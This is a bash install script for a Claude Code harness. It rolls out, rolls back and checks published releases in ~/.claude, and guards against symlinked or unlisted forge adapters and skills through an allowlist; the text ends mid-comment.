#!/usr/bin/env bash
# install.sh — put a RELEASE of this harness into effect in ~/.claude.
#
# Releases are kept side by side in a store outside every workspace and outside
# ~/.claude (default ~/.claude-harness; override: CLAUDE_HARNESS_STORE, an
# absolute path outside every git checkout). Each release is a published tag's
# tree, exported without a git directory. ~/.claude links through
# <store>/current, so the harness in effect is the release rolled out — never
# the clone this script runs from, whatever its branch or state (REQ-1029,
# REQ-1045). Everything Claude Code writes at runtime stays in ~/.claude.
#
# Usage:
#   bash scripts/install.sh --release <tag>  roll out a published release
#   bash scripts/install.sh --rollback       put the previous release back
#   bash scripts/install.sh                  repair the release in effect
#   bash scripts/install.sh --check          verify the machine against the
#                                            release in effect (any clone)
#   bash scripts/install.sh --check-workspace  verify THIS clone (runtime
#                                            leftovers, core.hooksPath)
#   --dry-run  print every action, change nothing;  --no-mcp  skip MCP
#   bash scripts/install.sh --print-projection  print what is projected
set -euo pipefail

REPO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
CLAUDE_DIR="$HOME/.claude"
# This script's own repo-relative path. Derived, not spelled, because
# --print-projection lists it: the projection DEFINITION is projected content
# too (see print_projection).
INSTALL_SELF_REL="$(basename "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)")/$(basename "${BASH_SOURCE[0]}")"

# Where projected content is READ from (SRC_DIR) and what the runtime links
# point THROUGH (LINK_ROOT). Both default to this checkout so a test that
# sources this file and calls one projection function still sees its fixture;
# main() points them at the release store before any mode runs — SRC_DIR at
# the release being judged, LINK_ROOT at <store>/current.
SRC_DIR="$REPO_DIR"
LINK_ROOT="$REPO_DIR"

MODE=repair
DRY_RUN=0
DO_MCP=1
RELEASE_TAG=''

# Asking for a workspace to be put into effect is refused with the reason, not
# met with "unknown argument" (REQ-1045): there is no such mode.
refuse_workspace_request() {
  echo "install.sh: '$1' asks for a workspace to be put into effect — refused. The harness in effect is always a published release from the store (install.sh --release <tag>); a workspace's change is exercised by running its tests from the workspace, and reaches sessions only by being released." >&2
  exit 2
}

while [ "$#" -gt 0 ]; do
  case "$1" in
    --dry-run) DRY_RUN=1 ;;
    --check)   MODE=check ;;
    --check-workspace) MODE=check-workspace ;;
    --no-mcp)  DO_MCP=0 ;;
    --rollback) MODE=rollback ;;
    --release)
      [ "$#" -ge 2 ] || { echo "install.sh: --release needs a tag (try --help)" >&2; exit 2; }
      MODE=release RELEASE_TAG="$2"
      shift
      ;;
    --release=*) MODE=release RELEASE_TAG="${1#--release=}" ;;
    --print-projection) MODE=print-projection ;;
    --workspace|--workspace=*|--from-workspace|--source|--source=*|--dev|--link-workspace)
      refuse_workspace_request "$1"
      ;;
    -h|--help)
      sed -n '2,21p' "${BASH_SOURCE[0]}" | sed 's/^# \{0,1\}//'
      exit 0
      ;;
    *)
      echo "install.sh: unknown argument '$1' (try --help)" >&2
      exit 2
      ;;
  esac
  shift
done

# Writes happen only in a mode that writes, and never under --dry-run. The
# checks and the rollout's preflight clear APPLY themselves.
APPLY=1
case "$MODE" in
  check|check-workspace|print-projection) APPLY=0 ;;
esac
[ "$DRY_RUN" -eq 0 ] || APPLY=0
# Set while a rollout judges a staged release BEFORE it is put into effect:
# findings about what is already in ~/.claude (a stray adapter, an unlisted
# skill) do not depend on the release, so they are reported by the apply pass
# that follows, not made a reason to keep the old release.
PREFLIGHT=0

fail=0
failures=()

say()  { echo "$*"; }
ok()   { echo "ok:   $*"; }
act()  { echo "  →   $*"; }
warn() { echo "warn: $*" >&2; }
bad()  { failures+=("$1"); fail=1; echo "FAIL: $1" >&2; }

# Everything that mutates the filesystem funnels through here so --dry-run and
# --check are pure by construction rather than by remembering to guard.
do_apply() { [ "$APPLY" -eq 1 ]; }

# Set when --dry-run *would* have replaced a ~/.claude symlink with a real
# directory but didn't. Without this, every later existence test still resolves
# through the old symlink into the repo working tree and reports nonsense
# ("templates exists and is not a symlink" — it's the repo's own templates/).
VIRTUAL_MIGRATION=0
# Paths the virtual migration *would* have moved into ~/.claude, so dry-run can
# still answer "will this file exist by the time we get here?" correctly.
VIRTUAL_MIGRATED_PATHS=()

# Would this ~/.claude-relative path exist at this point of a real run?
runtime_path_present() {
  local rel="$1"
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    [ -f "$CLAUDE_DIR/$rel" ]
    return
  fi
  local p
  for p in ${VIRTUAL_MIGRATED_PATHS+"${VIRTUAL_MIGRATED_PATHS[@]}"}; do
    [ "$p" = "$rel" ] && return 0
  done
  return 1
}

# ── Projection map ────────────────────────────────────────────────────────────
# "<link path relative to ~/.claude>|<target path relative to repo>"
projections() {
  cat <<'MAP'
CLAUDE.md|home/CLAUDE.md
agents|home/agents
hooks|home/hooks
boards|scripts/boards
templates|templates
MAP
}

# Skills are projected per skill (see project_skills), all from this directory,
# each linked as ~/.claude/<SKILLS_LINK_REL>/<skill>.
SKILLS_SRC_REL='home/skills'
SKILLS_LINK_REL='skills'
# The shared settings source render_settings merges into ~/.claude/settings.json.
SETTINGS_BASE_REL='home/settings.base.json'

# ── Forge-port projection (AB#639 / REQ-635) ─────────────────────────────────
# The forge port is what a drain uses to propose a change. Onboarded projects
# do not carry a copy of it, so the drain's documented ladder is
# "scripts/forge/port.sh in this repo, else ~/.claude/forge/port.sh" — and the
# second rung only exists if install.sh puts it there. Without this projection
# every onboarded repo either reaches back into a canonical dotfiles-claude
# checkout by absolute path or improvises a raw `gh`/`az` call, which is the
# undeclared substitute path REQ-635 forbids.
#
# Projected FILE BY FILE rather than as one directory symlink because exactly
# one file in scripts/forge/ must NOT be projected: queue.sh. The integration
# queue runs the mandatory gate OF THE REPOSITORY BEING CHANGED, so it ships in
# that repository by design (docs/forge-port.md § The integration queue). A
# runtime copy at ~/.claude/forge/queue.sh would be a hidden fork that silently
# runs THIS repo's gate against someone else's default branch — the exclusion
# is mechanical here rather than left to prose in a skill.
FORGE_SRC_REL='scripts/forge'
FORGE_LINK_REL='forge'
FORGE_NOT_PROJECTED='queue.sh'
# The forge files that are candidates for projection — also the pattern port.sh
# discovers platforms by, and the pattern a stray is recognised by.
FORGE_PORT_GLOB='*.sh'

# Basenames of the forge files that get projected, one per line.
#
# A source entry that is ITSELF a symlink is skipped, never projected: `[ -f ]`
# follows symlinks, so a committed `scripts/forge/x.sh -> /outside/anything`
# would otherwise be laundered into the runtime as a legitimate-looking adapter
# that port.sh will source. Skipping is not enough on its own (a silent skip is
# just a quieter hole), so the callers also REPORT them — see
# forge_refuse_source_symlinks.
forge_port_files() {
  local f name
  for f in "$SRC_DIR/$FORGE_SRC_REL"/$FORGE_PORT_GLOB; do
    [ -L "$f" ] && continue
    [ -f "$f" ] || continue
    name="${f##*/}"
    case "$name" in
      "$FORGE_NOT_PROJECTED") continue ;;
    esac
    printf '%s\n' "$name"
  done
}

# Source entries that are symlinks, one per line — the set forge_port_files
# deliberately drops.
forge_source_symlinks() {
  local f
  for f in "$SRC_DIR/$FORGE_SRC_REL"/$FORGE_PORT_GLOB; do
    [ -L "$f" ] || continue
    printf '%s\n' "${f##*/}"
  done
}

# Report every symlinked source entry as a failure. Called from BOTH apply and
# --check: a source symlink is a supply-chain finding about the repository, and
# it is a finding whether or not anyone has run a projection yet.
forge_refuse_source_symlinks() {
  local name
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    bad "$SRC_DIR/$FORGE_SRC_REL/$name is a symlink (→ $(readlink "$SRC_DIR/$FORGE_SRC_REL/$name")) — refusing to project it; the forge port must be real files in this repo, not a pointer outside it. Replace the link with the file, or delete it."
  done < <(forge_source_symlinks)
  return 0
}

# Entries in the RUNTIME forge directory that are not part of the projection,
# one per line.
#
# Enumerated with the same `find` port.sh itself uses to discover selectable
# platforms (`-maxdepth 1 -name '*.sh'`), NOT a shell glob: `"$dir"/*` skips
# dot-named files, so a planted `.evil.sh` was invisible to this scan while
# being perfectly visible — and sourceable — to the dispatcher. Mirroring the
# dispatcher's own view is the point; the set it can source is exactly the set
# that matters here, which is also why a non-sourceable straggler (a stray
# `.DS_Store`) is deliberately not a failure.
forge_strays() {
  local dir="$1" projected="$2" entry base
  [ -d "$dir" ] || return 0
  while IFS= read -r -d '' entry; do
    base="${entry##*/}"
    case "$projected" in
      *" $base "*) continue ;;
    esac
    printf '%s\n' "$base"
  done < <(find "$dir" -maxdepth 1 -name "$FORGE_PORT_GLOB" -print0 2>/dev/null)
}

# Report the strays found in <dir>. Shared by apply and --check so the two can
# never disagree about what counts as one. Never deletes anything: these are
# files in the user's home directory, and a projector that removes what it did
# not create is a worse failure mode than the drift it is reporting.
forge_report_strays() {
  local dir="$1" projected base
  projected="$(forge_port_file_set)"
  while IFS= read -r base; do
    [ -n "$base" ] || continue
    if [ "$base" = "$FORGE_NOT_PROJECTED" ]; then
      bad "$dir/$base exists — the integration queue must NOT be projected into the runtime; it ships in the repository being changed because it runs that repository's own gate. Remove it."
    else
      bad "$dir/$base is not part of the forge-port projection — port.sh would offer it as a selectable platform. Remove it (or add its source under $FORGE_SRC_REL/)."
    fi
  done < <(forge_strays "$dir" "$projected")
  return 0
}

# Is <path> usable as the runtime forge directory? A SYMLINK is refused rather
# than followed: every later check resolves through it, so the projection would
# certify a directory it never inspected — and port.sh, which resolves its own
# location with `cd -P`, would be looking somewhere else entirely. A plain file
# is refused too, because `mkdir -p` over one dies with a raw errno halfway
# through the run instead of saying what is wrong.
forge_dir_usable() {
  local dir="$1"
  if [ -L "$dir" ]; then
    bad "$dir is a symlink (→ $(readlink "$dir")) — the projected forge port must be a real directory; every check would otherwise resolve through the link and certify a directory it never inspected. Move it aside and re-run."
    return 1
  fi
  if [ -e "$dir" ] && [ ! -d "$dir" ]; then
    bad "$dir exists and is not a directory — move it aside and re-run."
    return 1
  fi
  return 0
}

# The same set as a space-delimited, space-padded string, for membership tests
# that must not decide an exit status through a pipe.
forge_port_file_set() {
  local name set=' '
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    set="$set$name "
  done < <(forge_port_files)
  printf '%s' "$set"
}

# ── External-skills allowlist (AB#664 / REQ-383) ─────────────────────────────
# Claude Code loads every skill directory in ~/.claude/skills, and a skill is
# executable content: its instructions run with the session's permissions. Only
# two kinds of entry may sit there:
#   * a first-party skill — the link this script makes to
#     $SRC_DIR/home/skills/<name> (reviewed content in this repo), and
#   * an external skill whose name scripts/skills-allowlist.json lists, and
#     only as a REAL directory: an allowlisted name that is a symlink is a
#     finding, because the name was reviewed, not wherever the link points.
#     The one admitted symlink form is the exact projected link
#     ~/.claude/skills/<name> -> $SRC_DIR/home/skills/<name>, for a
#     home/skills entry that is first-party or allowlisted; when an allowlisted
#     home/skills entry is itself a symlink it is projected with a `note:` line
#     naming where it resolves.
# The list ships EMPTY, so at the top rung every external skill is denied.
# That every entry carries its rationale is a review convention (the artifact's
# // comment); nothing checks it mechanically yet.
# Anything else is an UNLISTED external skill: a hand-dropped directory, a link
# to anywhere else, a dot-named directory, and Claude Code's claude.ai sync
# folder `synced` (judged like any other entry). The claude.ai skill-sync
# channel itself is closed by `syncClaudeAiSkills: false` in the shared
# settings (gated by validate-config.sh's AB#663 section); this install-time
# deny is the backstop if a `synced` folder appears anyway.
#
# Exactly two names are EXEMPT, matched whole: `.trash` and `.staging`, the
# folders Claude Code itself manages in ~/.claude/skills. It does not load the
# skills NESTED in them (as the AB#664 security review read the 2.1.316 binary,
# not tested at runtime in this repository: with syncClaudeAiSkills false it
# moves disabled synced skills to .trash at the next launch, at depth 2 or
# deeper; .staging is its sync staging folder). Its loader would still read a
# SKILL.md directly inside either, so one with its own SKILL.md (a file or a
# link) is judged like any other entry. Otherwise each is exempt only as a real
# directory, and each exemption prints a `note:` line so the output says what
# was not judged; a symlinked .trash or .staging is still a finding.
#
# A home/skills entry is OFFERED FOR PROJECTION — external, needing the same
# allowlist entry — when it is itself a symlink (judged whatever it points at
# now, a missing target included, since `[ -d ]` follows links and a dangling
# one can resolve later) or when it is a real directory that CONTAINS a symlink
# anywhere inside it, or a directory it cannot fully search. home/skills being
# a symlink, or resolving anywhere but $SRC_DIR/home/skills through a
# symlinked parent, is a finding on its own: at the top rung nothing is
# projected from it.
#
# Severity follows the governance rung of this repo
# (scripts/governance-profile.sh, from its .claude/gate.json): at the TOP rung
# an unlisted entry is a failure, and apply does not link an unlisted source
# link; below the top rung it is a warning and the projection proceeds as
# before. A per-dial override does not lower it: only lowering the rung does,
# which is a tracked edit to gate.json. A posture that cannot be resolved counts
# as the top rung.
#
# The allowlist is read ONLY from the tracked artifact in this repo; nothing in
# ~/.claude (an untracked file anyone with write access to the runtime can
# edit) can add a name. A missing, unreadable or malformed artifact is a
# failure at every rung and is read as an EMPTY list, so every external skill
# is then unlisted. Nothing here deletes anything: an unlisted entry is reported
# and left where it is, for the same reason forge_report_strays never deletes.
#
# The allowlist names skills; it does not pin their content (which revision an
# external skill is at is AB#663's subject, not this one's).
SKILLS_ALLOWLIST_REL='scripts/skills-allowlist.json'
SKILLS_ALLOWLIST_SCHEMA='skills-allowlist/v1'
# A name that can be allowlisted: a plain directory name, no leading dot, no
# separator, no whitespace — so it can never be '.', '..' or a path, and never
# collides with the space-padded set below. jq's `$` also matches before a
# trailing newline, so the predicate rejects a newline separately.
SKILLS_NAME_ERE='^[A-Za-z0-9][A-Za-z0-9._-]{0,127}$'

# skills_allowlist_problems <file> — print why <file> is not a valid
# skills-allowlist/v1 artifact and return 1, or print nothing and return 0.
# The SINGLE predicate for the artifact: install.sh applies it on load and the
# validate-config.sh section "External-skills allowlist artifact is well-formed
# (scripts/skills-allowlist.json, AB#664)" sources this file and calls it, so
# the two cannot disagree. Messages never echo a value read from the file (an
# entry is named by its position), so a crafted name cannot forge a line.
# Two halves, so skills_allowlist_load can judge the CONTENT of one snapshot
# and extract the names from that same snapshot.
skills_allowlist_problems() {
  skills_allowlist_path_problems "$1" || return 1
  skills_allowlist_content_problems "$1"
}

skills_allowlist_path_problems() {
  local f="$1"
  if [ -L "$f" ]; then
    echo "is a symlink — the allowlist must be the tracked file itself, not a pointer elsewhere"
    return 1
  fi
  if [ ! -e "$f" ]; then echo "is missing"; return 1; fi
  if [ ! -f "$f" ]; then echo "is not a regular file"; return 1; fi
  if [ ! -r "$f" ]; then echo "is not readable"; return 1; fi
  return 0
}

skills_allowlist_content_problems() {
  local f="$1" n dups why
  # Exactly one JSON value: `jq empty` accepts an empty file and a stream of
  # several values, and either would let the file read differently than it
  # resolves.
  if ! n="$(jq -s 'length' "$f" 2>/dev/null)"; then echo "is not valid JSON"; return 1; fi
  if [ "$n" != 1 ]; then echo "holds $n JSON values, not exactly one"; return 1; fi
  if ! jq -e 'type == "object"' "$f" >/dev/null 2>&1; then echo "is not a JSON object"; return 1; fi
  # Duplicate top-level keys: jq keeps the LAST, a reviewer reads the first, so
  # {"allow":[],"allow":["x"]} would allow x behind an empty-looking list.
  # Counted over --stream events, the same way scripts/governance-profile.sh
  # counts them for gate.json (a key is counted once whatever its value).
  if ! dups="$(jq -rn --stream '
        reduce (inputs | select((length == 2 and (.[0] | length) == 1)
                             or (length == 1 and (.[0] | length) == 2)) | .[0][0]) as $k
          ({}; .[$k | tostring] += 1)
        | [to_entries[] | select(.value > 1)] | length' "$f" 2>/dev/null)"; then
    echo "could not be scanned for duplicate keys"
    return 1
  fi
  if [ "$dups" != 0 ]; then
    echo "repeats a top-level key — the last occurrence silently wins, so the file does not read the way it resolves"
    return 1
  fi
  if ! why="$(jq -r --arg schema "$SKILLS_ALLOWLIST_SCHEMA" --arg ere "$SKILLS_NAME_ERE" '
        def pos(f): first(.allow | to_entries[] | select(.value | f) | .key + 1);
        def plain: test($ere) and (contains("\n") | not);
        if (keys - ["//", "allow", "schema"]) != [] then
          "has a top-level key other than schema, allow and //"
        elif .schema != $schema then "does not declare schema \($schema)"
        elif has("//") and (.["//"] | type) != "string" then "has a // comment that is not a string"
        elif (.allow | type) != "array" then "has no allow array"
        elif any(.allow[]; type != "string") then "allow entry #\(pos(type != "string")) is not a string"
        elif any(.allow[]; plain | not) then
          "allow entry #\(pos(plain | not)) is not a plain skill directory name (letters, digits, . _ -, not starting with . _ or -)"
        elif (.allow | length) != (.allow | unique | length) then
          "allow entry #\(.allow as $a | first(range(1; $a | length) as $i | select($a[$i] | IN($a[0:$i][])) | $i + 1)) repeats an earlier entry"
        else empty end' "$f" 2>/dev/null)"; then
    echo "could not be judged (jq failed)"
    return 1
  fi
  if [ -n "$why" ]; then
    printf '%s\n' "$why"
    return 1
  fi
  return 0
}

# The loaded allowlist: a space-padded set of names (" a b "), filled once per
# run by skills_allowlist_load. Empty (" ") until loaded and whenever the
# artifact is invalid — the fail-closed reading.
SKILLS_ALLOW=' '
SKILLS_ALLOW_LOADED=0
# The file is read ONCE, into a private snapshot: the content is judged and the
# names are extracted from that same copy, so a file replaced between the two
# cannot load names that were never judged. A failure at any step is a FAIL and
# the list stays empty.
skills_allowlist_load() {
  [ "$SKILLS_ALLOW_LOADED" -eq 1 ] && return 0
  SKILLS_ALLOW_LOADED=1
  SKILLS_ALLOW=' '
  local f="$SRC_DIR/$SKILLS_ALLOWLIST_REL" why='' snap names name
  if ! why="$(skills_allowlist_path_problems "$f")"; then
    :
  elif ! snap="$(mktemp "${TMPDIR:-/tmp}/install-skills-allowlist.XXXXXX" 2>/dev/null)"; then
    why="could not be snapshotted (the mktemp call failed)"
  else
    if ! cat -- "$f" >"$snap" 2>/dev/null || [ -L "$f" ]; then
      why="could not be read"
    elif ! why="$(skills_allowlist_content_problems "$snap")"; then
      :
    elif ! names="$(jq -r '.allow[]' "$snap" 2>/dev/null)"; then
      why="could not be read (jq failed extracting the allow entries)"
    fi
    rm -f "$snap"
  fi
  if [ -n "$why" ]; then
    bad "$f $why — the external-skills allowlist is read as EMPTY, so every skill in $CLAUDE_DIR/$SKILLS_LINK_REL that is not a projected first-party skill is unlisted. Restore the tracked file ({\"schema\":\"$SKILLS_ALLOWLIST_SCHEMA\",\"allow\":[]})."
    return 0
  fi
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    SKILLS_ALLOW="$SKILLS_ALLOW$name "
  done <<<"$names"
  return 0
}

# skills_is_allowed <name> — is <name> on the loaded allowlist? A name that
# could never be allowlisted (whitespace, a separator, a leading dot…) is
# refused before the set lookup, so "a b" cannot match the set " a b ".
skills_is_allowed() {
  local name="$1"
  case "$name" in
    ''|[._-]*|*[!A-Za-z0-9._-]*) return 1 ;;
  esac
  case "$SKILLS_ALLOW" in
    *" $name "*) return 0 ;;
  esac
  return 1
}

# skills_show <name> — an entry name as it may appear in a message: shell-quoted
# in the C locale, so a control or non-ASCII byte in a planted name is printed
# escaped and cannot start or disguise a line. The RAW name is capped at 120
# bytes before it is quoted, so the cut can never fall inside an escape or
# before a closing quote: what is shown is always one complete quoted word.
skills_show() {
  local LC_ALL=C s="$1" cut=''
  if [ "${#s}" -gt 120 ]; then
    s="${s:0:120}" cut='...[truncated]'
  fi
  printf '%q%s' "$s" "$cut"
}

# The severity of an unlisted external skill, resolved once per run and only
# when there is something to report: SKILLS_SEVERITY is fail or warn, and
# SKILLS_RUNG_NOTE says why. Called directly, never in $(…), so the globals
# survive.
SKILLS_SEVERITY=''
SKILLS_RUNG_NOTE=''
skills_resolve_severity() {
  [ -n "$SKILLS_SEVERITY" ] && return 0
  local posture='' profile='' top='' rc=0
  posture="$(bash "$SRC_DIR/scripts/governance-profile.sh" --repo "$SRC_DIR" --with-vocabulary 2>/dev/null)" || rc=$?
  if [ "$rc" -eq 0 ]; then
    profile="$(jq -r '.profile // empty' <<<"$posture" 2>/dev/null)" || profile=''
    top="$(jq -r '.vocabulary.profiles[0].name // empty' <<<"$posture" 2>/dev/null)" || top=''
  fi
  if [ -z "$profile" ] || [ -z "$top" ]; then
    SKILLS_SEVERITY=fail
    SKILLS_RUNG_NOTE="the governance rung of $SRC_DIR could not be resolved, so the top rung applies"
  elif [ "$profile" = "$top" ]; then
    SKILLS_SEVERITY=fail
    SKILLS_RUNG_NOTE="top rung '$top'"
  else
    SKILLS_SEVERITY=warn
    SKILLS_RUNG_NOTE="rung '$profile' is below the top rung '$top', where this fails"
  fi
  return 0
}

# skills_finding <message> — report an unlisted external skill at the resolved
# severity. Returns 1 at fail severity (the caller must not project it) and 0
# at warn severity. SKILLS_FINDINGS counts every report, so --check can tell
# whether it reported anything (a warning adds nothing to `failures`).
SKILLS_FINDINGS=0
skills_finding() {
  skills_resolve_severity
  SKILLS_FINDINGS=$((SKILLS_FINDINGS + 1))
  if [ "$SKILLS_SEVERITY" = fail ]; then
    bad "$1 [$SKILLS_RUNG_NOTE]"
    return 1
  fi
  warn "$1 [$SKILLS_RUNG_NOTE]"
  return 0
}

# skills_source_offered <name> — is home/skills/<name> OFFERED for projection
# (an external skill) rather than first-party? Pure. Prints why and returns 0
# when it is a symlink (whatever its target, a missing one included) or a real
# directory with a symlink anywhere inside it (`find` does not follow links, so
# it sees every one); a directory `find` cannot fully search counts as offered,
# the fail-closed reading — both a find error and a directory without u+rx,
# which BSD find skips with exit 0 when it is readable but not searchable.
# Returns 1 for a real directory with no symlink in it, and for a name with no
# such entry.
skills_source_offered() {
  local src="$SRC_DIR/$SKILLS_SRC_REL/$1" hit
  if [ -L "$src" ]; then
    printf 'is a symlink (→ %s)' "$(skills_show "$(readlink "$src")")"
    return 0
  fi
  [ -d "$src" ] || return 1
  if ! hit="$(find "$src" \( -type l -o \( -type d ! -perm -500 \) \) -print -quit 2>/dev/null)" \
     || [ "$hit" = "$src" ]; then
    printf 'could not be searched for symlinks inside it'
    return 0
  fi
  [ -n "$hit" ] || return 1
  if [ ! -L "$hit" ]; then
    printf 'holds a directory it cannot search, %s' "$(skills_show "${hit#"$src"/}")"
    return 0
  fi
  printf 'contains a symlink, %s (→ %s)' "$(skills_show "${hit#"$src"/}")" "$(skills_show "$(readlink "$hit")")"
  return 0
}

# skills_source_admitted <name> — may home/skills/<name> be projected? A real
# directory with no symlink in it is first-party: yes. An entry offered for
# projection (skills_source_offered): yes when allowlisted — with a note
# naming what it is and, for a symlink, where it resolves now, because the
# allowlist reviewed the name, not the link's target — otherwise reported, and
# refused at fail severity.
skills_source_admitted() {
  local name="$1" why src="$SRC_DIR/$SKILLS_SRC_REL/$1" to
  why="$(skills_source_offered "$name")" || return 0
  if skills_is_allowed "$name"; then
    if [ -L "$src" ]; then
      if to="$(cd -P "$src" 2>/dev/null && pwd)"; then
        why="$why, resolving to $(skills_show "$to")"
      else
        why="$why, which resolves to no directory now"
      fi
    fi
    say "note: $SRC_DIR/$SKILLS_SRC_REL/$(skills_show "$name") $why — allowlisted, so it is projected; the allowlist reviewed the name, not where it resolves"
    return 0
  fi
  skills_finding "$SRC_DIR/$SKILLS_SRC_REL/$(skills_show "$name") $why: an external skill offered for projection that $SKILLS_ALLOWLIST_REL does not name — at the top rung it is not projected. Name it in the allowlist (a reviewed change) or replace the link with the skill's files"
}

# skills_source_dir_usable — is home/skills itself a real directory? A symlink
# there makes every skill projected from it external content, not this
# repository's reviewed files. So is a symlink ABOVE it (home -> elsewhere):
# its physical path is compared with the repository's. Reported once (not per
# skill); returns 1 at fail severity, where the caller projects nothing from it.
skills_source_dir_usable() {
  local src="$SRC_DIR/$SKILLS_SRC_REL" phys repo
  if [ -L "$src" ]; then
    skills_finding "$src is a symlink (→ $(skills_show "$(readlink "$src")")) — every skill projected from it would be external content, not this repository's reviewed files, and at the top rung nothing is projected from it. Replace the link with the directory"
    return
  fi
  [ -d "$src" ] || return 0
  phys="$(cd -P "$src" 2>/dev/null && pwd)" || phys=''
  repo="$(cd -P "$SRC_DIR" 2>/dev/null && pwd)" || repo=''
  [ -n "$phys" ] && [ -n "$repo" ] && [ "$phys" = "$repo/$SKILLS_SRC_REL" ] && return 0
  if [ -n "$phys" ]; then
    phys="resolves to $(skills_show "$phys") through a symlinked parent"
  else
    phys="could not be resolved to a physical path"
  fi
  skills_finding "$src $phys, not $(skills_show "$repo/$SKILLS_SRC_REL") — every skill projected from it would be external content, not this repository's reviewed files, and at the top rung nothing is projected from it. Replace the link with the directory"
}

# skills_dir_usable <dir> — may the runtime skills directory be written into?
# Judged BEFORE mkdir and before any link is made, like forge_dir_usable: with
# a SYMLINK there every link would be written through it into wherever it
# points, and every skill Claude Code loads would come from there. That is a
# finding at the rung's severity, returning 1 at fail severity, where apply
# projects nothing. A non-directory fails at every rung (`mkdir -p` over it
# would die with a raw errno).
skills_dir_usable() {
  local dir="$1"
  if [ -L "$dir" ]; then
    skills_finding "$dir is a symlink (→ $(skills_show "$(readlink "$dir")")) — the runtime skills directory must be a real directory; every skill Claude Code loads would come from wherever the link points, and at the top rung install writes nothing through it. Move it aside and re-run"
    return
  fi
  if [ -e "$dir" ] && [ ! -d "$dir" ]; then
    bad "$dir exists and is not a directory — move it aside and re-run."
    return 1
  fi
  return 0
}

# skills_reserved_exempt <dir> <entry> <name> — is <entry> exactly .trash or
# .staging, Claude Code's own folders, AS A REAL DIRECTORY with no SKILL.md of
# its own? Then print a note naming the exemption, so the output says what was
# not judged, count it in SKILLS_EXEMPTED, and return 0. A symlink by one of
# those names, or one holding a SKILL.md (a file or a link) that the loader
# would read, is not exempt.
SKILLS_EXEMPTED=0
skills_reserved_exempt() {
  # DEFERRED: AB#885 — exemption and source-walk readability are judged by
  # mode bits today; an ACL-hidden or unsearchable folder is handled there
  # (access(2) checks), operator-signed deferral 2026-11-02 (R3-S12/R3-S13).
  local dir="$1" entry="$2" name="$3"
  case "$name" in
    .trash|.staging) ;;
    *) return 1 ;;
  esac
  if [ -L "$entry" ] || [ ! -d "$entry" ]; then
    return 1
  fi
  if [ -e "$entry/SKILL.md" ] || [ -L "$entry/SKILL.md" ]; then
    return 1
  fi
  SKILLS_EXEMPTED=$((SKILLS_EXEMPTED + 1))
  say "note: $dir/$name is Claude Code's own $name folder, a real directory with no SKILL.md of its own; Claude Code does not load the skills nested in it, so it is exempt from the external-skills allowlist and its contents are not judged"
  return 0
}

# skills_report_unlisted <dir> — report every entry of the runtime skills
# directory that is not admitted. Admitted are: the projected link to a
# home/skills entry that is first-party or allowlisted; an allowlisted name as
# a real directory; Claude Code's reserved folders (skills_reserved_exempt).
# Enumerated with `find`, not a glob, so dot-named entries are seen too. A
# plain FILE is skipped: Claude Code loads a skill from a directory, so a stray
# file (.DS_Store) is not one; a symlink is judged whatever it points at now,
# because its target can change later. The directory itself is judged by
# skills_dir_usable. A directory find cannot list (a search-only mode, a read
# error) is a finding, not an empty one: find's failure arrives as an empty
# record, which no listed entry can be.
skills_report_unlisted() {
  local dir="$1" entry base
  [ -e "$dir" ] || return 0
  while IFS= read -r -d '' entry; do
    if [ -z "$entry" ]; then
      skills_finding "$dir could not be listed in full, so the external skills in it were not judged — Claude Code may still load them. Make it readable (chmod u+rx) and re-run" || true
      continue
    fi
    base="${entry##*/}"
    if [ -L "$entry" ] && [ "$(readlink "$entry")" = "$LINK_ROOT/$SKILLS_SRC_REL/$base" ]; then
      # The projected link: first-party unless its source is offered for
      # projection and not allowlisted (a link made earlier, at a lower rung
      # or by hand, to a source that is a symlink or holds one, a dangling
      # one included).
      if ! skills_source_offered "$base" >/dev/null || skills_is_allowed "$base"; then
        continue
      fi
      skills_finding "$dir/$(skills_show "$base") links to $LINK_ROOT/$SKILLS_SRC_REL/$(skills_show "$base"), an external skill offered for projection that $SKILLS_ALLOWLIST_REL does not name — Claude Code loads it in every session. Remove the link, or name it in the allowlist (a reviewed change)" || true
      continue
    fi
    skills_reserved_exempt "$dir" "$entry" "$base" && continue
    if [ -f "$entry" ] && [ ! -L "$entry" ]; then
      continue
    fi
    if skills_is_allowed "$base"; then
      [ -L "$entry" ] || continue
      skills_finding "$dir/$(skills_show "$base") is allowlisted by name but is a symlink (→ $(skills_show "$(readlink "$entry")")) — an allowlisted external skill is admitted only as a real directory, because the name was reviewed, not wherever a link points. Replace the link with the skill's files" || true
      continue
    fi
    skills_finding "$dir/$(skills_show "$base") is an external skill that $SKILLS_ALLOWLIST_REL does not name — Claude Code loads it in every session. Remove it, or name it in the allowlist (a reviewed change)" || true
  done < <(find "$dir/" -mindepth 1 -maxdepth 1 -print0 2>/dev/null || printf '\0')
  return 0
}

# ── --print-projection (AB#698 / REQ-710) ────────────────────────────────────
# What the runtime is projected FROM, as data — the exact content of
# home/hooks/projection.list (a test asserts byte equality, so the two cannot
# drift; regenerate with `bash scripts/install.sh --print-projection >
# home/hooks/projection.list`). One entry per line:
#
#   <kind>|<repo path>|<link under ~/.claude>|<child glob>|<excluded children>
#
#   link     ~/.claude/<link> is a symlink to <repo path>         (projections)
#   each     every child of <repo path> matching <child glob> ('*/' = directories),
#            minus the excluded names, is linked as ~/.claude/<link>/<child>;
#            a file glob also means nothing ELSE matching it may sit there
#   content  not linked, but the runtime is derived from it (rendered settings,
#            the projection definition itself)
#
# The merge-to-main runtime-currency gate reads this list — from the default
# branch, as a git blob — and EXECUTES NOTHING (home/hooks/lib.sh
# hook_runtime_currency). It is derived here from the projection definitions
# above rather than restated, so a new projection cannot be added without the
# gate comparing it. Pure — touches nothing.
print_projection() {
  local link target
  printf '%s\n' '# home/hooks/projection.list — what the runtime is projected from (AB#698).'
  printf '%s\n' '# GENERATED by: bash scripts/install.sh --print-projection (do not edit by hand)'
  printf '%s\n' '# kind|repo path|link under ~/.claude|child glob|excluded children'
  while IFS='|' read -r link target; do
    [ -n "$target" ] || continue
    printf 'link|%s|%s||\n' "$target" "$link"
  done < <(projections)
  # The FIRST-PARTY skills projection: every real directory under the skills
  # source ("$SKILLS_SRC_REL"/*/), each linked by project_skills; the gate
  # skips a symlinked child ("a symlink is never projected"). project_skills
  # also gates on the AB#664 allowlist, which this map does not encode: a real
  # directory that holds a symlink is linked only when allowlisted (otherwise
